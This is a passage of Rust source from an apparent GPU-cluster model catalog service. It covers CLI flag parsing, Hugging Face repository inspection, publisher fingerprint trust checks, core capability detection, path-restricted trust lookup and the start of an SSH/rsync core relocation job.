        let (flag, inline_val) = match tok.split_once('=') {
            Some((k, v)) => (k, Some(v)),
            None => (tok, None),
        };
        let next_val = |idx: usize| -> Option<&str> {
            inline_val.or_else(|| {
                tokens
                    .get(idx + 1)
                    .copied()
                    .filter(|s| !s.starts_with("--"))
            })
        };
        match flag {
            "--embedding-table-storage" => {
                if let Some(v) = next_val(i)
                    && matches!(v, "disk" | "ram")
                {
                    flags.embedding_table_storage = Some(v.to_owned());
                }
            }
            "--embedding-table-cache-size" => {
                if let Some(v) = next_val(i) {
                    flags.embedding_table_cache_size = Some(v.to_owned());
                }
            }
            "--embedding-table-workers" => {
                if let Some(v) = next_val(i).and_then(|s| s.parse::<u32>().ok())
                    && matches!(v, 1 | 2 | 4 | 8)
                {
                    flags.embedding_table_workers = Some(v);
                }
            }
            "--embedding-table-resident-scales" => {
                flags.embedding_table_resident_scales = Some(true);
            }
            "--no-embedding-table-resident-scales" => {
                flags.embedding_table_resident_scales = Some(false);
            }
            "--mtp-draft-tokens" => {
                if let Some(v) = next_val(i).and_then(|s| s.parse::<u32>().ok())
                    && v <= 16
                {
                    flags.mtp_draft_tokens = Some(v);
                }
            }
            "--mtp-adaptive-verification" => {
                flags.mtp_adaptive_verification = Some(true);
            }
            "--no-mtp-adaptive-verification" => {
                flags.mtp_adaptive_verification = Some(false);
            }
            "--mtp-adaptive-verification-alpha" => {
                if let Some(v) = next_val(i).and_then(|s| s.parse::<f64>().ok())
                    && v.is_finite()
                    && v > 0.0
                {
                    flags.mtp_adaptive_verification_alpha = Some(v);
                }
            }
            "--lossless-kv-compression" => {
                if let Some(v) = next_val(i)
                    && matches!(v, "off" | "cpu" | "gpu")
                {
                    flags.lossless_kv_compression = Some(v.to_owned());
                }
            }
            "--memory-limit" => {
                if let Some(v) = next_val(i) {
                    flags.memory_limit = Some(v.to_owned());
                }
            }
            "--port" => {
                if let Some(v) = next_val(i).and_then(|s| s.parse::<u16>().ok()) {
                    flags.port = Some(v);
                }
            }
            _ => {}
        }
        i += 1;
    }
}

/// Find cluster nodes whose GPUs are currently free (not held by a running group), ordered by name.
pub fn free_cluster_nodes(store: &Store) -> Vec<String> {
    let live = store.live();
    let Some(nodes) = live["nodes"].as_object() else {
        return Vec::new();
    };
    let mut free = Vec::new();
    for (name, node) in nodes {
        if node["reachable"].as_bool() != Some(true) {
            continue;
        }
        let gpus = node["gpus"].as_array();
        let busy = gpus.is_some_and(|arr| {
            arr.iter()
                .any(|g| g["group"].as_str().is_some_and(|s| !s.is_empty()))
        });
        if !busy {
            free.push(name.clone());
        }
    }
    free.sort();
    free
}

/// Inspect any user-provided Hugging Face FLARE core link (or `owner/repo[@rev]`) dynamically,
/// returning a full pre-download confirmation report: hardware branches (`gb10`, `gb202`, `gb300`,
/// etc.), sizes vs disk free space, Engram flags, cluster compatibility, recommended `gb10` run
/// flags parsed from the model README, suggested free nodes, and ready-to-run download commands.
pub async fn inspect_hf_core_repo(app: &App, raw_url: &str) -> Result<Value, CatalogError> {
    let Some((repo, requested_rev)) = parse_hf_link(raw_url) else {
        return Err(CatalogError::BadRequest(format!(
            "invalid Hugging Face repository link '{raw_url}'"
        )));
    };
    let (cluster_platform, cluster_gpus) = detect_cluster_hardware(&app.store);
    let cores_dir = app.config.catalog.effective_cores_dir();
    let flare_core_cache = CatalogConfig::flare_core_cache_dir();
    let (disk_total_bytes, disk_free_bytes) = statvfs_bytes(&cores_dir);
    let cores_is_network_fs = is_network_fs(&cores_dir);
    let storage_warning = if cores_is_network_fs == Some(true) {
        Some(format!(
            "cores_dir ({}) appears to be on a network filesystem (NFS/SMB); point [catalog].cores_dir at local NVMe so Flare does not stream core weights over the network",
            cores_dir.display()
        ))
    } else {
        None
    };
    let mut entry = fetch_core_repo_entry(
        &repo,
        "custom",
        requested_rev.clone(),
        cluster_platform.as_deref(),
        cluster_gpus,
        &cores_dir,
        true,
    )
    .await
    .map_err(CatalogError::Internal)?;

    let modality_index = recipe_modality_index(app, false).await;
    apply_recipe_modality(&mut entry, &modality_index);

    let orbit_cores = app.cores().await.ok();
    let orbit_ls = app.ls().await.ok();
    annotate_cached_nodes(&mut entry, orbit_cores.as_deref(), orbit_ls.as_deref());

    let recommended_variant = requested_rev
        .as_deref()
        .and_then(|r| entry.variants.iter().find(|v| v.revision == r))
        .or_else(|| {
            entry
                .variants
                .iter()
                .find(|v| v.matches_cluster && !v.archive)
        })
        .or_else(|| entry.variants.first());

    // Fetch README from the recommended hardware branch first, then fallback to `main`.
    let mut readme_text = None;
    let mut readme_source = None;
    let mut readme_revs: Vec<&str> = Vec::new();
    if let Some(rv) = recommended_variant {
        readme_revs.push(rv.revision.as_str());
    }
    readme_revs.push("main");
    for rev in readme_revs {
        let enc_rev = encode_hf_revision(rev);
        let url = format!("https://huggingface.co/{repo}/raw/{enc_rev}/README.md");
        if let Ok(text) = fetch_text(&url).await
            && !text.trim().is_empty()
        {
            readme_text = Some(text);
            readme_source = Some(rev.to_owned());
            break;
        }
    }
    let (readme_commands, recommended_flags) = readme_text
        .as_deref()
        .map(extract_readme_run_recommendations)
        .unwrap_or_default();

    // Check publisher.json on the cluster-matching platform branch (`gb10`, `gb10-tp*`) FIRST,
    // then fall back to `main` ONLY if the platform branch omits `publisher.json` (avoiding
    // accidentally steering operators to a `gb202` core on `main`).
    let mut publisher_profile: Option<Value> = None;
    let mut publisher_warning: Option<String> = None;
    let primary_rev = recommended_variant.map(|v| v.revision.as_str());
    let mut pub_revs: Vec<&str> = Vec::new();
    if let Some(rev) = primary_rev {
        pub_revs.push(rev);
    }
    if primary_rev != Some("main") {
        pub_revs.push("main");
    }
    for rev in pub_revs {
        let enc_rev = encode_hf_revision(rev);
        let url = format!("https://huggingface.co/{repo}/raw/{enc_rev}/publisher.json");
        if let Ok(text) = fetch_text(&url).await
            && let Some(parsed) = parse_publisher_json(&text, rev)
        {
            if primary_rev.is_some_and(|pr| pr != rev) {
                let pr = primary_rev.unwrap();
                publisher_warning = Some(format!(
                    "Branch '{pr}' has no publisher.json, but 'main' does. Chaldea keeps '{pr}' for hardware safety (avoiding non-GB10 cores on 'main') and will fetch publisher.json from 'main' alongside '{pr}' during download."
                ));
            }
            publisher_profile = Some(parsed);
            break;
        }
    }

    let live = app.store.live();
    let mut all_nodes: Vec<String> = live["nodes"]
        .as_object()
        .map(|m| m.keys().cloned().collect())
        .unwrap_or_default();
    all_nodes.sort();
    let free_nodes = free_cluster_nodes(&app.store);
    let busy_nodes: Vec<String> = all_nodes
        .iter()
        .filter(|n| !free_nodes.contains(n))
        .cloned()
        .collect();
    let per_node_mem_bytes = extract_per_node_mem_bytes(&live);
    let tp_size = infer_recommended_tp(
        recommended_variant,
        &readme_commands,
        per_node_mem_bytes,
        all_nodes.len(),
    );
    let used_ports: Vec<u16> = app
        .store
        .all_url_hints()
        .values()
        .filter_map(|u| crate::prom::parse_http_url(u).map(|(_, p)| p))
        .collect();
    let valid_placements = crate::control::compute_placements(
        &app.config.topology,
        &all_nodes,
        &busy_nodes,
        tp_size,
        &used_ports,
    );
    let suggested_nodes: Vec<String> = valid_placements
        .first()
        .map(|p| p.nodes.clone())
        .unwrap_or_else(|| free_nodes.iter().take(tp_size).cloned().collect());
    let suggested_roce_flag = valid_placements.first().and_then(|p| p.roce_flag.clone());
    let suggested_port = valid_placements
        .first()
        .map(|p| p.port_suggestion)
        .unwrap_or_else(|| crate::control::suggest_serving_port(&used_ports));
    let fits_disk = match (
        recommended_variant.and_then(|v| v.total_bytes),
        disk_free_bytes,
    ) {
        (Some(need), Some(free)) => Some(free >= need),
        _ => None,
    };

    Ok(json!({
        "cluster_platform": cluster_platform,
        "cluster_gpus": cluster_gpus,
        "cores_dir": cores_dir,
        "flare_core_cache": flare_core_cache,
        "disk_total_bytes": disk_total_bytes,
        "disk_free_bytes": disk_free_bytes,
        "is_network_fs": cores_is_network_fs,
        "repo": entry,
        "report": {
            "requires_confirmation": true,
            "recommended_revision": recommended_variant.map(|v| &v.revision),
            "cached_on_nodes": recommended_variant.map(|v| &v.cached_on_nodes),
            "fits_disk": fits_disk,
            "storage_warning": storage_warning,
            "free_nodes": free_nodes,
            "suggested_tp": tp_size,
            "suggested_nodes": suggested_nodes,
            "suggested_roce_flag": suggested_roce_flag,
            "suggested_port": suggested_port,
            "valid_placements": valid_placements,
            "readme_revision": readme_source,
            "readme_commands": readme_commands,
            "recommended_flags": recommended_flags,
            "publisher_profile": publisher_profile,
            "publisher_warning": publisher_warning,
        }
    }))
}

fn parse_publisher_json(raw: &str, branch: &str) -> Option<Value> {
    let val: Value = serde_json::from_str(raw).ok()?;
    let obj = val.as_object()?;
    let name = obj
        .get("name")
        .or_else(|| obj.get("publisher"))
        .or_else(|| obj.get("display_name"))
        .and_then(Value::as_str)
        .map(str::to_owned);
    let namespace = obj
        .get("namespace")
        .or_else(|| obj.get("id"))
        .and_then(Value::as_str)
        .map(str::to_owned);
    let official_source = obj
        .get("official_source")
        .or_else(|| obj.get("source"))
        .or_else(|| obj.get("url"))
        .and_then(Value::as_str)
        .map(str::to_owned);
    let license = obj
        .get("license")
        .and_then(Value::as_str)
        .map(str::to_owned);
    let fingerprint = obj
        .get("fingerprint")
        .or_else(|| obj.get("key_fingerprint"))
        .and_then(Value::as_str)
        .or_else(|| {
            obj.get("keys")
                .and_then(Value::as_array)
                .and_then(|arr| arr.first())
                .and_then(|k| {
                    k.get("fingerprint")
                        .or_else(|| k.get("sha256"))
                        .or_else(|| k.get("key_id"))
                        .and_then(Value::as_str)
                })
        })
        .map(str::to_owned);
    Some(json!({
        "name": name,
        "namespace": namespace,
        "fingerprint": fingerprint,
        "official_source": official_source,
        "license": license,
        "branch": branch,
    }))
}

fn normalize_sha256_fingerprint(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    let hex = if trimmed
        .as_bytes()
        .get(..7)
        .is_some_and(|p| p.eq_ignore_ascii_case(b"sha256:"))
    {
        &trimmed[7..]
    } else {
        trimmed
    };
    if hex.len() == 64 && hex.bytes().all(|b| b.is_ascii_hexdigit()) {
        Some(hex.to_ascii_lowercase())
    } else {
        None
    }
}

fn is_revoked_or_untrusted_table(tbl: &toml::map::Map<String, toml::Value>) -> bool {
    tbl.get("revoked").and_then(toml::Value::as_bool) == Some(true)
        || tbl.get("trusted").and_then(toml::Value::as_bool) == Some(false)
}

fn is_denylist_key(key_lower: &str) -> bool {
    key_lower.contains("revoked")
        || key_lower.contains("blocked")
        || key_lower.contains("untrusted")
        || key_lower.contains("denied")
}

fn is_fingerprint_key(key_lower: &str) -> bool {
    matches!(
        key_lower,
        "fingerprint"
            | "fingerprints"
            | "key"
            | "keys"
            | "sha256"
            | "trusted_keys"
            | "approved_keys"
    )
}

#[derive(Default)]
struct TrustManifest {
    /// Publisher namespace -> pinned 64-hex signing key fingerprints.
    /// An empty set means the namespace was explicitly trusted without key pinning.
    by_namespace: HashMap<String, std::collections::HashSet<String>>,
    /// Top-level fingerprints not scoped to a publisher namespace table.
    unscoped_fingerprints: std::collections::HashSet<String>,
}

fn collect_fingerprints_in(
    val: &toml::Value,
    parent_key: Option<&str>,
    out: &mut std::collections::HashSet<String>,
) {
    match val {
        toml::Value::String(s) => {
            if parent_key.is_some_and(is_fingerprint_key)
                && let Some(fp) = normalize_sha256_fingerprint(s)
            {
                out.insert(fp);
            }
        }
        toml::Value::Array(arr) => {
            for item in arr {
                collect_fingerprints_in(item, parent_key, out);
            }
        }
        toml::Value::Table(tbl) => {
            if is_revoked_or_untrusted_table(tbl) {
                return;
            }
            for (k, v) in tbl {
                let key_lower = k.to_ascii_lowercase();
                if is_denylist_key(&key_lower) {
                    continue;
                }
                collect_fingerprints_in(v, Some(key_lower.as_str()), out);
            }
        }
        _ => {}
    }
}

fn collect_table_namespaces(tbl: &toml::map::Map<String, toml::Value>) -> Vec<String> {
    let mut out = Vec::new();
    for (k, v) in tbl {
        let key_lower = k.to_ascii_lowercase();
        if !matches!(key_lower.as_str(), "namespace" | "namespaces" | "publisher") {
            continue;
        }
        match v {
            toml::Value::String(s) => {
                let ns = s.trim();
                if !ns.is_empty() {
                    out.push(ns.to_owned());
                }
            }
            toml::Value::Array(arr) => {
                for item in arr {
                    if let Some(s) = item.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                        out.push(s.to_owned());
                    }
                }
            }
            _ => {}
        }
    }
    out
}

fn collect_publisher_table(
    slug: Option<&str>,
    tbl: &toml::map::Map<String, toml::Value>,
    manifest: &mut TrustManifest,
) {
    if is_revoked_or_untrusted_table(tbl) {
        return;
    }
    let mut nss = collect_table_namespaces(tbl);
    if nss.is_empty()
        && let Some(s) = slug.map(str::trim).filter(|s| !s.is_empty())
    {
        nss.push(s.to_owned());
    }
    let mut fps = std::collections::HashSet::new();
    collect_fingerprints_in(&toml::Value::Table(tbl.clone()), None, &mut fps);
    if nss.is_empty() {
        manifest.unscoped_fingerprints.extend(fps);
    } else {
        for ns in nss {
            manifest
                .by_namespace
                .entry(ns)
                .or_default()
                .extend(fps.iter().cloned());
        }
    }
}

fn collect_trust_manifest(
    val: &toml::Value,
    parent_key: Option<&str>,
    manifest: &mut TrustManifest,
) {
    match val {
        toml::Value::String(s) => {
            if parent_key.is_some_and(is_fingerprint_key)
                && let Some(fp) = normalize_sha256_fingerprint(s)
            {
                manifest.unscoped_fingerprints.insert(fp);
            } else if matches!(
                parent_key,
                Some("namespace" | "namespaces" | "publisher" | "publishers")
            ) {
                let ns = s.trim();
                if !ns.is_empty() {
                    manifest.by_namespace.entry(ns.to_owned()).or_default();
                }
            }
        }
        toml::Value::Array(arr) => {
            for item in arr {
                if let toml::Value::Table(sub) = item {
                    collect_publisher_table(None, sub, manifest);
                } else {
                    collect_trust_manifest(item, parent_key, manifest);
                }
            }
        }
        toml::Value::Table(tbl) => {
            if is_revoked_or_untrusted_table(tbl) {
                return;
            }
            let has_nested_tables = tbl.values().any(|v| {
                v.is_table()
                    || v.as_array()
                        .is_some_and(|a| a.iter().any(toml::Value::is_table))
            });
            if parent_key.is_none()
                && !has_nested_tables
                && tbl
                    .keys()
                    .any(|k| matches!(k.to_ascii_lowercase().as_str(), "namespace" | "publisher"))
            {
                collect_publisher_table(None, tbl, manifest);
                return;
            }
            for (k, v) in tbl {
                let key_lower = k.to_ascii_lowercase();
                if is_denylist_key(&key_lower) {
                    continue;
                }
                if let toml::Value::Table(sub) = v {
                    if matches!(parent_key, Some("publishers" | "namespaces")) {
                        collect_publisher_table(Some(k), sub, manifest);
                    } else if !collect_table_namespaces(sub).is_empty() {
                        collect_publisher_table(None, sub, manifest);
                    } else {
                        collect_trust_manifest(v, Some(key_lower.as_str()), manifest);
                    }
                } else {
                    collect_trust_manifest(v, Some(key_lower.as_str()), manifest);
                }
            }
        }
        _ => {}
    }
}

/// Parse `~/.config/flare/trust.toml` with `toml::Value` and match exact 64-hex SHA-256
/// fingerprints bound per publisher namespace (never raw substring matching, comment hits,
/// cross-publisher spoofing, or key-pinning bypass by omitting `"fingerprint"`).
fn trust_toml_mentions(
    trust_raw: &str,
    namespace: Option<&str>,
    fingerprint: Option<&str>,
) -> bool {
    let Ok(parsed) = toml::from_str::<toml::Value>(trust_raw) else {
        return false;
    };
    let mut manifest = TrustManifest::default();
    collect_trust_manifest(&parsed, None, &mut manifest);

    let ns_opt = namespace.map(str::trim).filter(|s| !s.is_empty());
    if let Some(raw_fp) = fingerprint {
        let Some(fp) = normalize_sha256_fingerprint(raw_fp) else {
            return false;
        };
        if let Some(ns) = ns_opt {
            return match manifest.by_namespace.get(ns) {
                Some(fps) => fps.contains(&fp),
                None => manifest.unscoped_fingerprints.contains(&fp),
            };
        }
        return manifest.unscoped_fingerprints.contains(&fp)
            || manifest.by_namespace.values().any(|fps| fps.contains(&fp));
    }
    if let Some(ns) = ns_opt {
        return manifest
            .by_namespace
            .get(ns)
            .is_some_and(std::collections::HashSet::is_empty);
    }
    false
}

/// Check whether `dir_name` / `canon_target` is in use by ANY running Orbit group —
/// both saved groups (`ls.saved`) AND unsaved/ephemeral launches (`ls.nodes[*].groups`).
async fn check_dir_unused_by_running_groups(
    app: &App,
    ls: &crate::flare::Ls,
    dir_name: &str,
    candidate: &Path,
    canon_target: &Path,
    verb: &str,
) -> Result<(), CatalogError> {
    let core_matches = |raw: &str, core_canon: Option<&Path>| -> bool {
        let path_str = raw
            .split_once(':')
            .filter(|(_, p)| p.starts_with('/'))
            .map_or(raw, |(_, p)| p);
        let core_path = Path::new(path_str);
        core_path.starts_with(canon_target)
            || core_path.starts_with(candidate)
            || core_canon.is_some_and(|p| p.starts_with(canon_target))
    };

    // Only record names of *running* saved groups so a stopped saved group never masks a
    // live ephemeral group launched under the same name.
    let mut running_saved_names = std::collections::HashSet::new();
    for saved in &ls.saved {
        if saved.state != "running" {
            continue;
        }
        running_saved_names.insert(saved.name.as_str());
        let path_str = saved
            .core
            .split_once(':')
            .filter(|(_, p)| p.starts_with('/'))
            .map_or(saved.core.as_str(), |(_, p)| p);
        let core_canon = tokio::fs::canonicalize(Path::new(path_str)).await.ok();
        if core_matches(&saved.core, core_canon.as_deref()) {
            return Err(CatalogError::Conflict(format!(
                "cannot {verb} '{dir_name}': running group '{}' uses it",
                saved.name
            )));
        }
    }

    // Also inspect all live groups reported on every node (catching ephemeral `persistent: false`
    // launches even when they share a name with a stopped saved group, H4 / M-1).
    for node in &ls.nodes {
        for run in &node.groups {
            if !run.running {
                continue;
            }
            if let Some(tracked_core) = app.ephemeral_core_for(&run.name) {
                let path_str = tracked_core
                    .split_once(':')
                    .filter(|(_, p)| p.starts_with('/'))
                    .map_or(tracked_core.as_str(), |(_, p)| p);
                let core_canon = tokio::fs::canonicalize(Path::new(path_str)).await.ok();
                if core_matches(&tracked_core, core_canon.as_deref()) {
                    return Err(CatalogError::Conflict(format!(
                        "cannot {verb} '{dir_name}': unsaved running group '{}' uses it",
                        run.name
                    )));
                }
                continue;
            }
            if running_saved_names.contains(run.name.as_str()) {
                continue;
            }
            // Externally launched (or name-shadowed) running group whose core path Orbit `ls`
            // does not expose: fail closed so weights are never removed out from under a live model.
            return Err(CatalogError::Conflict(format!(
                "cannot {verb} '{dir_name}': running group '{}' is active with an unverified core path (stop it first)",
                run.name
            )));
        }
    }
    Ok(())
}

/// Detected modality & diffusion capabilities from a local core's `manifest.json` or diffusers
/// `model_index.json` metadata (HyperFlare `#952`).
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct CoreModalityInfo {
    /// `"diffusion"`, `"omni"`, or `"text"`.
    pub modality: &'static str,
    /// Metadata file that provided this capability classification
    /// (`"manifest.json"`, `"rank0/manifest.json"`, or `"model_index.json"`).
    pub source: &'static str,
    pub zero_kv: bool,
    pub image_editing: bool,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub resolutions: Vec<String>,
}

fn read_small_json_file(path: &Path) -> Option<Value> {
    const MAX_JSON_BYTES: u64 = 2 * 1024 * 1024;
    let file = fs::File::open(path).ok()?;
    let meta = file.metadata().ok()?;
    if !meta.is_file() || meta.len() > MAX_JSON_BYTES {
        return None;
    }
    let mut raw = String::new();
    file.take(MAX_JSON_BYTES).read_to_string(&mut raw).ok()?;
    serde_json::from_str(&raw).ok()
}

fn parse_manifest_capabilities(v: &Value, source: &'static str) -> Option<CoreModalityInfo> {
    let mut has_diffusion = false;
    let mut has_text = false;
    let mut explicit_zero_kv: Option<bool> = None;
    let mut image_editing = false;
    let mut resolutions: Vec<String> = Vec::new();

    if let Some(mod_str) = v
        .get("architecture")
        .and_then(|a| a.get("modality"))
        .and_then(Value::as_str)
        .or_else(|| v.get("modality").and_then(Value::as_str))
        && let Some((_, rhs)) = mod_str.split_once("->")
    {
        let parts: Vec<&str> = rhs.split('+').map(str::trim).collect();
        if parts.iter().any(|p| p.eq_ignore_ascii_case("image")) {
            has_diffusion = true;
        }
        if parts.iter().any(|p| p.eq_ignore_ascii_case("text")) {
            has_text = true;
        }
    }

    if let Some(graphs) = v.get("graphs") {
        let iter_graphs: Vec<&Value> = if let Some(arr) = graphs.as_array() {
            arr.iter().collect()
        } else if let Some(obj) = graphs.as_object() {
            obj.values().collect()
        } else {
            Vec::new()
        };
        for g in iter_graphs {
            if let Some(op) = g
                .get("operation")
                .or_else(|| g.get("kind"))
                .and_then(Value::as_str)
            {
                let up = op.to_ascii_uppercase();
                if matches!(
                    up.as_str(),
                    "DIFFUSION_ENCODE" | "DIFFUSION_DENOISE" | "DIFFUSION_DECODE"
                ) {
                    has_diffusion = true;
                } else if matches!(
                    up.as_str(),
                    "PREFILL"
                        | "TERMINAL_PREFILL"
                        | "SCORED_PREFILL"
                        | "DECODE"
                        | "SPECULATIVE"
                        | "MIXED"
                        | "RESUME"
                ) {
                    has_text = true;
                }
            }
            if let Some(outputs) = g
                .get("outputs")
                .or_else(|| g.get("output_bindings"))
                .and_then(Value::as_array)
            {
                for out in outputs {
                    if let Some(kind) = out.get("kind").and_then(Value::as_str) {
                        let up = kind.to_ascii_uppercase();
                        if matches!(
                            up.as_str(),
                            "IMAGE_RGB_U8" | "IMAGE_RGBA_U8" | "IMAGE_PREVIEW_RGB_U8"
                        ) {
                            has_diffusion = true;
                        } else if up == "TEXT_TOKENS" {
                            has_text = true;
                        }
                    }
                }
            }
        }
    }

    if let Some(flag) = v.get("zero_kv").and_then(Value::as_bool) {
        explicit_zero_kv = Some(flag);
    } else if let Some(count) = v
        .get("kv_cache")
        .and_then(|kv| kv.get("layers").or_else(|| kv.get("blocks")))
        .and_then(Value::as_u64)
    {
        explicit_zero_kv = Some(count == 0);
    }

    if v.get("image_editing").and_then(Value::as_bool) == Some(true)
        || v.get("capabilities")
            .and_then(|c| c.get("image_editing"))
            .and_then(Value::as_bool)
            == Some(true)
    {
        image_editing = true;
    }

    if let Some(arr) = v.get("resolutions").and_then(Value::as_array) {
        for item in arr {
            if let Some(s) = item.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                let owned = s.to_owned();
                if !resolutions.contains(&owned) {
                    resolutions.push(owned);
                }
            }
        }
    }
    if let Some(arr) = v
        .get("image_outputs")
        .or_else(|| v.get("capabilities").and_then(|c| c.get("image_outputs")))
        .and_then(Value::as_array)
    {
        for item in arr {
            if let (Some(w), Some(h)) = (
                item.get("width").and_then(Value::as_u64),
                item.get("height").and_then(Value::as_u64),
            ) && w > 0
                && h > 0
            {
                let res = format!("{w}x{h}");
                if !resolutions.contains(&res) {
                    resolutions.push(res);
                }
            }
        }
    }

    if has_diffusion && has_text {
        Some(CoreModalityInfo {
            modality: "omni",
            source,
            zero_kv: explicit_zero_kv.unwrap_or(false),
            image_editing,
            resolutions,
        })
    } else if has_diffusion {
        Some(CoreModalityInfo {
            modality: "diffusion",
            source,
            zero_kv: explicit_zero_kv.unwrap_or(true),
            image_editing,
            resolutions,
        })
    } else if has_text {
        Some(CoreModalityInfo {
            modality: "text",
            source,
            zero_kv: explicit_zero_kv.unwrap_or(false),
            image_editing,
            resolutions: Vec::new(),
        })
    } else {
        None
    }
}

/// Inspect a local core directory for diffusion/omni capability metadata without reading weights.
pub fn inspect_core_manifest_capabilities(dir: &Path) -> Option<CoreModalityInfo> {
    for rel in ["manifest.json", "rank0/manifest.json"] {
        if let Some(val) = read_small_json_file(&dir.join(rel))
            && let Some(info) = parse_manifest_capabilities(&val, rel)
        {
            return Some(info);
        }
    }
    if let Some(val) = read_small_json_file(&dir.join("model_index.json"))
        && let Some(class_name) = val.get("_class_name").and_then(Value::as_str)
    {
        let lower = class_name.to_ascii_lowercase();
        let has_diffusers_layout = dir.join("scheduler").is_dir() || dir.join("vae").is_dir();
        let is_known_image_pipeline = [
            "diffusion",
            "flux",
            "zimage",
            "qwenimage",
            "cosmos",
            "sdxl",
            "sd3",
        ]
        .iter()
        .any(|kw| lower.contains(kw));
        if lower.contains("pipeline") && (has_diffusers_layout || is_known_image_pipeline) {
            return Some(CoreModalityInfo {
                modality: "diffusion",
                source: "model_index.json",
                zero_kv: true,
                image_editing: false,
                resolutions: Vec::new(),
            });
        }
    }
    None
}

/// Inspect a local FLARE core path for `publisher.json` and check whether its publisher/key is
/// already trusted in `~/.config/flare/trust.toml`.
///
/// Restricted strictly to canonical paths inside configured storage roots (`cores_dir`,
/// `models_dir`, or Flare's local core cache) so `read`-scope keys cannot probe arbitrary
/// filesystem locations.
pub async fn inspect_core_trust(app: &App, raw_core: &str) -> Result<Value, CatalogError> {
    let trimmed = raw_core.trim();
    if trimmed.is_empty() {
        return Err(CatalogError::BadRequest(
            "core query param is required".into(),
        ));
    }
    if trimmed.contains('\0') {
        return Err(CatalogError::BadRequest("invalid core path".into()));
    }
    // Strip optional `<node>:` prefix if present.
    let path_str = trimmed
        .split_once(':')
        .filter(|(_, p)| p.starts_with('/'))
        .map_or(trimmed, |(_, p)| p);
    let path = Path::new(path_str);
    if !path.is_absolute()
        || path
            .components()
            .any(|c| matches!(c, std::path::Component::ParentDir))
    {
        return Err(CatalogError::BadRequest(
            "core path must be an absolute path inside configured storage roots".into(),
        ));
    }
    let dir = if path_str.ends_with(".safetensors") {
        path.parent().unwrap_or(path)
    } else {
        path
    };
    let mut allowed_roots = Vec::new();
    for root in [
        app.config.catalog.effective_cores_dir(),
        app.config.catalog.models_dir.clone(),
        CatalogConfig::flare_core_cache_dir(),
    ] {
        if let Ok(canon) = tokio::fs::canonicalize(&root).await {
            allowed_roots.push(canon);
        }
    }
    let canon_dir = tokio::fs::canonicalize(dir).await.map_err(|_| {
        CatalogError::BadRequest(
            "core path must live inside configured cores_dir, models_dir, or Flare core cache"
                .into(),
        )
    })?;
    let canon_dir = if tokio::fs::metadata(&canon_dir)
        .await
        .is_ok_and(|m| m.is_file())
    {
        canon_dir.parent().unwrap_or(&canon_dir).to_path_buf()
    } else {
        canon_dir
    };
    if !allowed_roots.iter().any(|root| canon_dir.starts_with(root)) {
        return Err(CatalogError::BadRequest(
            "core path must live inside configured cores_dir, models_dir, or Flare core cache"
                .into(),
        ));
    }

    let pub_path = canon_dir.join("publisher.json");
    let pub_exists = tokio::fs::metadata(&pub_path).await.is_ok();
    let profile = if pub_exists {
        tokio::fs::read_to_string(&pub_path)
            .await
            .ok()
            .and_then(|raw| parse_publisher_json(&raw, "local"))
    } else {
        None
    };

    let trust_path =
        std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".config/flare/trust.toml"));
    let trust_raw = match &trust_path {
        Some(p) => tokio::fs::read_to_string(p).await.unwrap_or_default(),
        None => String::new(),
    };
    let namespace = profile.as_ref().and_then(|p| p["namespace"].as_str());
    let fingerprint = profile.as_ref().and_then(|p| p["fingerprint"].as_str());
    // Fail closed when `publisher.json` is present on disk but fails to parse, rather than
    // implicitly treating malformed trust metadata as trusted.
    let (trusted, trust_warning) = match (pub_exists, &profile) {
        (false, _) => (true, None),
        (true, Some(_)) => (
            trust_toml_mentions(&trust_raw, namespace, fingerprint),
            None,
        ),
        (true, None) => (
            false,
            Some("publisher.json exists but could not be parsed; explicit trust approval required"),
        ),
    };

    let capabilities = tokio::task::spawn_blocking({
        let dir = canon_dir.clone();
        move || inspect_core_manifest_capabilities(&dir)
    })
    .await
    .ok()
    .flatten();

    let mut out = json!({
        "core": trimmed,
        "has_publisher_json": pub_exists,
        "publisher_keys_path": pub_exists.then(|| pub_path.display().to_string()),
        "publisher": profile.as_ref().and_then(|p| p["name"].clone().into()),
        "namespace": profile.as_ref().and_then(|p| p["namespace"].clone().into()),
        "fingerprint": profile.as_ref().and_then(|p| p["fingerprint"].clone().into()),
        "official_source": profile.as_ref().and_then(|p| p["official_source"].clone().into()),
        "license": profile.as_ref().and_then(|p| p["license"].clone().into()),
        "trusted": trusted,
        "needs_approval": pub_exists && !trusted,
    });
    if let Some(w) = trust_warning {
        out["warning"] = json!(w);
    }
    if let Some(caps) = capabilities {
        out["capabilities"] = json!(caps);
    }
    Ok(out)
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RelocateCoreRequest {
    pub dir_name: String,
    /// `"cold_storage"` (archive to `models_dir`) or `"node"` (copy to `target_node`'s `cores_dir` via SSH).
    pub destination: String,
    #[serde(default)]
    pub target_node: Option<String>,
    /// Remove the controller's `cores_dir/<dir_name>` copy after verified transfer.
    #[serde(default)]
    pub delete_source: bool,
    /// When true, validate all destination/allowlist/running-group checks and return an exact
    /// transfer preview without acquiring the fleet lease, running cp/ssh/rsync, or mutating disk.
    #[serde(default)]
    pub dry_run: bool,
}

fn build_remote_mkdir_cmd(remote_parent: &str) -> String {
    crate::maint::shell_join(&[
        "mkdir".to_owned(),
        "-p".to_owned(),
        "--".to_owned(),
        remote_parent.to_owned(),
    ])
}

/// Outcome of `POST /api/cores/relocate`: synchronous `200 OK` preview when `dry_run: true`,
/// or `202 Accepted` async cancellable `DownloadJob` (streaming on `/api/downloads/stream` and
/// holding `FleetLease` until completion/cancellation) when `dry_run: false`.
#[derive(Debug)]
pub enum RelocateOutcome {
    Preview(Value),
    Started {
        job: Box<DownloadJob>,
        destination: String,
        target_node: Option<String>,
        new_path: Option<PathBuf>,
        new_core_ref: Option<String>,
        delete_source: bool,
    },
}

enum RelocateTaskPlan {
    ColdStorage {
        src: PathBuf,
        dest: PathBuf,
        dir_name: String,
        delete_source: bool,
        cp_bin: PathBuf,
    },
    Node {
        src: PathBuf,
        dir_name: String,
        target_node: String,
        remote_parent: String,
        candidates: Vec<String>,
        mkdir_cmd: String,
        delete_source: bool,
        ssh_bin: PathBuf,
        rsync_bin: PathBuf,
    },
}

const RELOCATE_SSH_RSH: &str = "ssh -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10 -o ServerAliveInterval=15 -o ServerAliveCountMax=3";

async fn run_relocate_job(
    app: Arc<App>,
